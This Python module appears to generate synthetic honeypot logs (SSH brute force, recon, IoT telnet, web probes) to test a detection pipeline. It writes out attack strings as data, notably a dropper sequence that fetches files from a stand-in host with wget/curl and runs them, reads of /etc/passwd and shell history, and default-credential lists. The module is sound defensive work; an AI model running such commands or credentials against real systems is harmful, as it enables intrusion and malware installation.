"""Synthetic but realistic honeypot traffic.

Each scenario returns raw records in the format the real source produces:
Cowrie JSON log records (``cowrie.*``), Dionaea-style ingest events
(``dionaea.*``) and web-honeypot ingest events (``web.*``). They are fed through
the same normaliser and pipeline as real data.
"""

from __future__ import annotations

import hashlib
import random
from collections.abc import Callable
from datetime import datetime, timedelta

COWRIE_SENSOR = "cowrie-01"
DIONAEA_SENSOR = "dionaea-01"
WEB_SENSOR = "web-01"

IPV4_POOL = (
    [f"203.0.113.{i}" for i in range(2, 255)]
    + [f"198.51.100.{i}" for i in range(2, 255)]
    + [f"192.0.2.{i}" for i in range(2, 255)]
)
IPV6_POOL = [f"2001:db8:{i:x}::{j:x}" for i in range(1, 6) for j in range(1, 4)]
MALWARE_HOST = "198.51.100.23"

SSH_CLIENTS = [
    "SSH-2.0-Go",
    "SSH-2.0-libssh_0.9.6",
    "SSH-2.0-libssh2_1.10.0",
    "SSH-2.0-paramiko_3.4.0",
    "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.6",
    "SSH-2.0-PuTTY_Release_0.80",
]
COMMON_CREDS = [
    ("root", "123456"),
    ("root", "root"),
    ("admin", "admin"),
    ("root", "password"),
    ("ubuntu", "ubuntu"),
    ("pi", "raspberry"),
    ("oracle", "oracle"),
    ("test", "test"),
    ("user", "user"),
    ("git", "git"),
    ("postgres", "postgres"),
    ("root", "1qaz2wsx"),
    ("admin", "admin123"),
    ("root", "P@ssw0rd"),
    ("ftpuser", "ftpuser"),
    ("root", "toor"),
    ("support", "support"),
    ("guest", "guest"),
    ("root", "12345678"),
    ("hadoop", "hadoop"),
]
IOT_CREDS = [
    ("root", "xc3511"),
    ("root", "vizxv"),
    ("admin", "admin"),
    ("root", "888888"),
    ("root", "default"),
    ("support", "support"),
    ("root", "Zte521"),
]
RECON = [
    "uname -a",
    "cat /proc/cpuinfo | grep name | wc -l",
    "free -m | grep Mem",
    "whoami",
    "ls -lh $(which ls)",
    "crontab -l",
    "w",
    "top -bn1 | head -5",
    "lscpu | grep Model",
    "cat /etc/os-release",
    "nproc",
    "df -h",
]
HUMAN_COMMANDS = [
    "ls",
    "ls -la",
    "cd /hoem",
    "cd /home",
    "ls",
    "cat /etc/passwd",
    "sudo -l",
    "history",
    "cat ~/.bash_history",
    "ps aux",
    "netstat -tulpn",
    "ls /var/www",
    "exit",
]
WEB_PATHS = [
    "/wp-login.php",
    "/.env",
    "/phpmyadmin/",
    "/admin/",
    "/.git/config",
    "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
    "/cgi-bin/luci",
    "/boaform/admin/formLogin",
]
WEB_AGENTS = [
    "Mozilla/5.0 zgrab/0.x",
    "python-requests/2.31.0",
    "curl/8.5.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36",
]


def _ts(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%S.%fZ")


class Clock:
    def __init__(self, rng: random.Random, start: datetime):
        self.rng, self.t = rng, start

    def tick(self, lo: float = 0.3, hi: float = 3.0) -> datetime:
        self.t += timedelta(seconds=self.rng.uniform(lo, hi))
        return self.t


def _session_id(rng: random.Random) -> str:
    return f"{rng.getrandbits(48):012x}"


def _fake_hash(rng: random.Random, n: int = 64) -> str:
    return hashlib.sha256(rng.getrandbits(64).to_bytes(8, "big")).hexdigest()[:n]


class CowrieSession:
    def __init__(self, rng, ip, start, *, telnet=False):
        self.rng, self.ip, self.clock = rng, ip, Clock(rng, start)
        self.sid = _session_id(rng)
        self.records: list[dict] = []
        self.telnet = telnet
        self.start = start

    def add(self, eid, lo=0.3, hi=3.0, **fields):
        t = self.clock.tick(lo, hi)
        self.records.append(
            {
                "eventid": eid,
                "session": self.sid,
                "src_ip": self.ip,
                "sensor": COWRIE_SENSOR,
                "timestamp": _ts(t),
                **fields,
            }
        )

    def connect(self):
        self.add(
            "cowrie.session.connect",
            0,
            0.1,
            src_port=self.rng.randint(32768, 60999),
            dst_ip="172.20.0.5",
            dst_port=2223 if self.telnet else 2222,
            protocol="telnet" if self.telnet else "ssh",
            message=f"New connection: {self.ip}",
        )
        if not self.telnet:
            version = self.rng.choice(SSH_CLIENTS)
            self.add("cowrie.client.version", version=version, message=f"Remote SSH version: {version}")

    def login(self, creds, ok=False):
        u, p = creds
        eid = "cowrie.login.success" if ok else "cowrie.login.failed"
        self.add(
            eid, username=u, password=p, message=f"login attempt [{u}/{p}] {'succeeded' if ok else 'failed'}"
        )

    def command(self, cmd, lo=0.5, hi=4.0):
        self.add("cowrie.command.input", lo, hi, input=cmd, message=f"CMD: {cmd}")

    def close(self):
        t = self.clock.tick(0.2, 2)
        dur = round((t - self.start).total_seconds(), 1)
        self.records.append(
            {
                "eventid": "cowrie.session.closed",
                "session": self.sid,
                "src_ip": self.ip,
                "sensor": COWRIE_SENSOR,
                "timestamp": _ts(t),
                "duration": str(dur),
                "message": f"Connection lost after {dur} seconds",
            }
        )
        return self.records


# ── scenarios ───────────────────────────────────────────────────────────────


def ssh_bruteforce(rng, ip, start):
    s = CowrieSession(rng, ip, start)
    s.connect()
    for _ in range(rng.choice([3, 5, 8, 12, 15, 25, 40])):
        s.login(rng.choice(COMMON_CREDS))
    return s.close()


def ssh_recon(rng, ip, start):
    s = CowrieSession(rng, ip, start)
    s.connect()
    for _ in range(rng.randint(0, 4)):
        s.login(rng.choice(COMMON_CREDS))
    s.login(rng.choice(COMMON_CREDS[:6]), ok=True)
    for cmd in rng.sample(RECON, rng.randint(2, 6)):
        s.command(cmd)
    return s.close()


def ssh_dropper(rng, ip, start):
    s = CowrieSession(rng, ip, start)
    s.connect()
    s.login(("root", rng.choice(["123456", "admin", "root"])), ok=True)
    name = rng.choice(["bins.sh", "x86", "kinsing", "sshd-update", "dota3.tar.gz"])
    url = f"http://{MALWARE_HOST}/{name}"
    s.command("cd /tmp || cd /var/run || cd /dev/shm")
    s.command(f"wget {url}; curl -O {url}")
    digest = hashlib.sha256(name.encode()).hexdigest()  # same payload name -> same sample
    s.add(
        "cowrie.session.file_download",
        url=url,
        shasum=digest,
        destfile=name,
        outfile=f"var/lib/cowrie/downloads/{digest}",
        message=f"Downloaded URL ({url})",
    )
    s.command(f"chmod 777 {name}; ./{name}; rm -rf {name}")
    return s.close()


def ssh_human(rng, ip, start):
    """Slow, typo-prone interactive session: the kind worth catching."""
    s = CowrieSession(rng, ip, start)
    s.connect()
    s.login(("admin", "admin"))
    s.login(("root", "root"), ok=True)
    for cmd in HUMAN_COMMANDS[: rng.randint(6, len(HUMAN_COMMANDS))]:
        s.command(cmd, 4, 40)
    return s.close()


def telnet_iot(rng, ip, start):
    s = CowrieSession(rng, ip, start, telnet=True)
    s.connect()
    for creds in rng.sample(IOT_CREDS, rng.randint(2, 5)):
        s.login(creds)
    if rng.random() < 0.4:
        s.login(("root", "xc3511"), ok=True)
        for cmd in ["enable", "system", "shell", "sh", "/bin/busybox ECCHI"]:
            s.command(cmd, 0.2, 1)
    return s.close()


def _dionaea(ip, t, kind, proto, port, **extra):
    return {
        "eventid": f"dionaea.{kind}.{proto}",
        "src_ip": ip,
        "sensor": DIONAEA_SENSOR,
        "timestamp": _ts(t),
        "protocol": proto,
        "dst_port": port,
        **extra,
    }


def dionaea_probe(rng, ip, start):
    proto, port = rng.choice(
        [
            ("smb", 445),
            ("smb", 445),
            ("http", 80),
            ("mssql", 1433),
            ("mysql", 3306),
            ("ftp", 21),
            ("sip", 5060),
            ("https", 443),
        ]
    )
    session = f"dionaea-sim-{_session_id(rng)}"
    clock = Clock(rng, start)
    recs = [
        _dionaea(
            ip,
            clock.tick(0, 0.1),
            "connection",
            proto,
            port,
            session=session,
            src_port=rng.randint(1024, 65000),
        )
    ]
    if proto in ("mssql", "mysql", "ftp") and rng.random() < 0.7:
        users = {"mssql": ["sa", "admin"], "mysql": ["root", "mysql"], "ftp": ["anonymous", "admin"]}[proto]
        for _ in range(rng.randint(2, 12)):
            recs.append(
                _dionaea(
                    ip,
                    clock.tick(0.1, 1),
                    "login",
                    proto,
                    port,
                    session=session,
                    username=rng.choice(users),
                    password=rng.choice(["", "123456", "password", "sa"]),
                )
            )
    if proto == "smb" and rng.random() < 0.15:
        md5 = hashlib.md5(f"wannacry-{rng.randint(1, 3)}".encode()).hexdigest()  # noqa: S324
        recs.append(
            _dionaea(
                ip,
                clock.tick(1, 3),
                "download",
                "complete",
                port,
                session=session,
                protocol="smb",
                md5=md5,
                url=f"smb://{ip}/IPC$/payload.exe",
            )
        )
    return recs


def port_scan(rng, ip, start):
    clock = Clock(rng, start)
    ports = rng.sample(
        [
            (21, "ftp"),
            (23, "telnet"),
            (80, "http"),
            (443, "https"),
            (445, "smb"),
            (1433, "mssql"),
            (3306, "mysql"),
            (5060, "sip"),
            (1723, "pptp"),
            (11211, "memcached"),
            (1883, "mqtt"),
        ],
        rng.randint(6, 10),
    )
    return [
        _dionaea(ip, clock.tick(0.2, 5), "connection", proto, port, session=f"dionaea-sim-{_session_id(rng)}")
        for port, proto in ports
    ]


def web_attack(rng, ip, start):
    """Events as a future web-application honeypot would post them (web.*)."""
    clock = Clock(rng, start)
    session = f"web-sim-{_session_id(rng)}"
    ua = rng.choice(WEB_AGENTS)
    base = {
        "src_ip": ip,
        "sensor": WEB_SENSOR,
        "session": session,
        "dst_port": 443,
        "protocol": "https",
        "user_agent": ua,
    }
    recs = []
    for path in rng.sample(WEB_PATHS, rng.randint(1, 4)):
        recs.append(
            {
                **base,
                "eventid": "web.request",
                "timestamp": _ts(clock.tick(0.1, 2)),
                "method": "GET",
                "path": path,
                "status": 404,
            }
        )
    if rng.random() < 0.5:
        for _ in range(rng.randint(2, 10)):
            u, p = rng.choice(COMMON_CREDS)
            recs.append(
                {
                    **base,
                    "eventid": "web.login.failed",
                    "timestamp": _ts(clock.tick(0.5, 3)),
                    "method": "POST",
                    "path": "/wp-login.php",
                    "username": u,
                    "password": p,
                }
            )
    if rng.random() < 0.3:
        recs.append(
            {
                **base,
                "eventid": "web.exploit",
                "timestamp": _ts(clock.tick(0.5, 2)),
                "method": "POST",
                "path": "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
                "input": "<?php echo md5('phpunit'); ?>",
            }
        )
    return recs


SCENARIOS: list[tuple[Callable, int]] = [
    (ssh_bruteforce, 40),
    (dionaea_probe, 30),
    (ssh_recon, 9),
    (telnet_iot, 7),
    (web_attack, 7),
    (ssh_dropper, 3),
    (port_scan, 2),
    (ssh_human, 1),
]


def pick_ip(rng: random.Random) -> str:
    # A minority of sources come back repeatedly, as real scanners do.
    if rng.random() < 0.03:
        return rng.choice(IPV6_POOL)
    if rng.random() < 0.35:
        return rng.choice(IPV4_POOL[:40])
    return rng.choice(IPV4_POOL)


def scenario(rng: random.Random, start: datetime) -> list[dict]:
    funcs, weights = zip(*SCENARIOS, strict=True)
    func = rng.choices(funcs, weights)[0]
    return func(rng, pick_ip(rng), start)


def history(rng: random.Random, end: datetime, days: int, per_day: int) -> list[list[dict]]:
    """Scenarios spread over ``days`` before ``end`` with a day/night rhythm."""
    out = []
    total = days * per_day
    for _ in range(total):
        offset = rng.random() * days * 86400
        start = end - timedelta(seconds=offset)
        hour = start.hour
        if 2 <= hour <= 6 and rng.random() < 0.35:  # quieter early-morning UTC
            continue
        out.append(scenario(rng, start))
    return out
